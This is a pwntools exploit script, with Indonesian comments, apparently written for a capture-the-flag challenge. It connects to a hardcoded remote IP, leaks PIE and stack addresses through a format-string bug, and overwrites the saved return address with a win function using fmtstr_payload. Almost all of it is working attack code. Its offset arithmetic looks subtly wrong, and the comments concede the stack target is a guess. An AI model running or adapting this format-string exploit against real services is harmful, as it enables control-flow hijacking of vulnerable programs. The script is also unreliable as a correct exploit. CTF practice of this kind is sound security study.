from pwn import *

# Setup binary
exe = './chall'
elf = ELF(exe)
context.binary = elf

# Koneksi ke server
io = remote('178.128.24.96', 432)

# --- TAHAP 1: LEAK ---
# Kita gunakan offset 1 untuk PIE dan offset 14 untuk Stack
io.sendlineafter("siapa?", "%1$p.%14$p")

io.recvuntil("catat nama dulu ya:\n")
line = io.recvline().decode().strip()
leaks = line.split('.')

# Parsing hasil leak
pie_leak = int(leaks[0], 16)
stack_leak = int(leaks[1], 16)

# Hitung Base & Win
# Karena leak offset 1 berakhir 310, dan win offset 1310:
pie_base = pie_leak - 0x1310 
win_addr = pie_base + 0x1310

# Hitung target (Return Address di stack)
# Berdasarkan pengamatan, biasanya stack_leak menunjuk ke suatu tempat.
# Kamu mungkin perlu menyesuaikan offset ini (misal -0x8 atau -0x10) 
# agar tepat menunjuk ke Saved RIP milik fungsi vuln.
target_addr = stack_leak 

log.info(f"PIE Base: {hex(pie_base)}")
log.info(f"Win Address: {hex(win_addr)}")
log.info(f"Target Stack: {hex(target_addr)}")

# --- TAHAP 2: WRITE ---
# Offset input kita adalah 6 (dari %70252e...)
# Kita timpa Return Address (target_addr) dengan win_addr
payload = fmtstr_payload(6, {target_addr: win_addr})

io.sendlineafter("curhat terakhir:", payload)

# Interaksi untuk ambil flag
io.interactive()
